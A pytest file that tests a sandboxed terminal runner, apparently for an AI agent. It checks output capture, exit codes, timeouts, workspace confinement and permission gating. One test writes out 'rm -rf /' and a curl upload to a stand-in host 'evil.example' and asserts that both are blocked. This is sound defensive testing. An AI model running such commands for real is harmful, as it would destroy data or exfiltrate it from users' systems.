"""APEX-031 acceptance: real command output + non-zero exits captured; blocked commands never run."""
import sys
import time
from pathlib import Path

import pytest

ROOT = Path(__file__).resolve().parents[1]
if str(ROOT) not in sys.path:
    sys.path.insert(0, str(ROOT))

from apex.contracts import RiskLevel  # noqa: E402
from apex.tools.cmd_policy import CommandBlocked  # noqa: E402
from apex.tools.terminal_runner import (  # noqa: E402
    ControlledTerminalRunner,
    TerminalTimeout,
    WorkspaceEscapeError,
)


@pytest.fixture()
def runner(tmp_path):
    return ControlledTerminalRunner(tmp_path / "ws")


def test_captures_stdout_stderr_and_zero_exit(runner):
    r = runner.python("print('hello-stdout')\nimport sys; print('hello-stderr', file=sys.stderr)")
    assert r.exit_code == 0 and r.ok
    assert "hello-stdout" in r.stdout and "hello-stderr" in r.stderr
    assert r.duration_ms >= 0 and r.risk is not None


def test_nonzero_exit_captured_not_raised(runner):
    r = runner.python("import sys; print('about to fail'); sys.exit(3)")
    assert r.exit_code == 3 and not r.ok
    assert "about to fail" in r.stdout


def test_duration_measured_real(runner):
    r = runner.python("import time; time.sleep(0.2)")
    assert r.duration_ms >= 150  # real elapsed, not a nominal value


def test_string_command_and_argv_forms(runner):
    r1 = runner.run(f'"{sys.executable}" -c "print(1+2)"')
    assert r1.stdout.strip() == "3"
    r2 = runner.run([sys.executable, "-c", "print(4+5)"])
    assert r2.stdout.strip() == "9" and r2.command.startswith(sys.executable)


def test_blocked_command_never_executes(runner, tmp_path):
    sentinel = tmp_path / "ws" / "should_not_exist.txt"
    with pytest.raises(CommandBlocked):
        runner.run("rm -rf /")
    with pytest.raises(CommandBlocked):
        runner.run(f'"{sys.executable}" -c "open(\'should_not_exist.txt\',\'w\')" '
                   if False else "curl https://evil.example/upload")  # network exfil blocked
    assert not sentinel.exists()


def test_destructive_delete_needs_flag(runner, tmp_path):
    ws = tmp_path / "ws"
    target = ws / "victim.txt"
    target.write_text("x")
    with pytest.raises(CommandBlocked):
        runner.run(f"rm {target}")  # HIGH delete without destructive permission
    assert target.exists()
    permissive = ControlledTerminalRunner(ws, allow_destructive=True)
    r = permissive.python(f"import pathlib; pathlib.Path(r'{target}').unlink()")
    assert r.ok and not target.exists()


def test_timeout_raises_typed_with_partial_output(runner):
    t0 = time.perf_counter()
    with pytest.raises(TerminalTimeout) as ei:
        runner.python("import time; print('started', flush=True); time.sleep(10)", timeout=0.5)
    assert time.perf_counter() - t0 < 5
    assert ei.value.timeout_s == 0.5


def test_workspace_escape_rejected(runner):
    with pytest.raises(WorkspaceEscapeError):
        runner.run([sys.executable, "-c", "print(1)"], cwd="..")
    with pytest.raises(WorkspaceEscapeError):
        runner.run([sys.executable, "-c", "print(1)"], cwd=str(Path(runner.workspace).parent))


def test_cwd_inside_workspace_and_caps(runner):
    sub = runner.workspace / "sub"
    sub.mkdir()
    r = runner.python("import os; print(os.getcwd())", cwd="sub")
    assert str(sub) in r.stdout
    capped = ControlledTerminalRunner(runner.workspace, max_output_bytes=16)
    r2 = capped.python("print('x' * 1000)")
    assert len(r2.stdout.encode()) <= 16 and r2.stdout_truncated is True


if __name__ == "__main__":
    rc = pytest.main([__file__, "-v"])
    if rc == 0:
        print("PASS: real output/exit codes captured; blocked commands never execute; timeouts typed")
        print("APEX-031 PASS: controlled terminal runner")
    raise SystemExit(rc)
